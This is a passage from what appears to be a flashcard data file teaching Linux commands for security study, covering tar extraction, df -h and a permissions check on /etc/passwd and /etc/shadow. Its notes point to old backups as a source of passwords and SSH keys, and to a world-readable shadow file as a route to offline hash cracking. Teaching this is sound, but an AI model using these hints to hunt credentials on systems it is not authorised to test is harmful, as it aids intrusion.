    flagBreakdown: [
      { part: 'tar', meaningSimple: 'Tape Archive utility.' },
      { part: '-x', meaningSimple: 'Extract files from an archive.' },
      { part: '-z', meaningSimple: 'Decompress through gzip (.gz).' },
      { part: '-v -f backup.tar.gz', meaningSimple: 'Verbose file list (-v) from the specified archive file (-f).' }
    ],
    cyberLinuxConnection:
      'Old site backups in /var/backups or /opt often contain previous passwords, SSH keys, or database dumps.'
  },
  {
    id: 'fc-53',
    number: 53,
    category: 'PrivEsc & Defense',
    frontGoal: 'Check available disk space across all mounted partitions in human-readable gigabytes/megabytes.',
    exactCommand: 'df -h',
    flagBreakdown: [
      { part: 'df', meaningSimple: 'Disk Free — reports filesystem disk space usage.' },
      { part: '-h', meaningSimple: 'Human-readable sizes (MB, GB) instead of raw block counts.' }
    ],
    cyberLinuxConnection:
      'Helps sysadmins diagnose full-disk outages caused by runaway logs and reveals unusual mounted shares or containers.'
  },
  {
    id: 'fc-54',
    number: 54,
    category: 'PrivEsc & Defense',
    frontGoal: 'Audit /etc/shadow permissions to verify that password hashes are readable ONLY by root/shadow.',
    exactCommand: 'ls -l /etc/passwd /etc/shadow',
    flagBreakdown: [
      { part: 'ls -l', meaningSimple: 'Long listing showing exact permission strings and owners.' },
      { part: '/etc/passwd /etc/shadow', meaningSimple: 'Compare world-readable account info (/etc/passwd) vs restricted password hashes (/etc/shadow).' }
    ],
    cyberLinuxConnection:
      'If /etc/shadow is ever accidentally world-readable, any low-privilege user can copy root’s password hash for offline cracking.'
  }
];
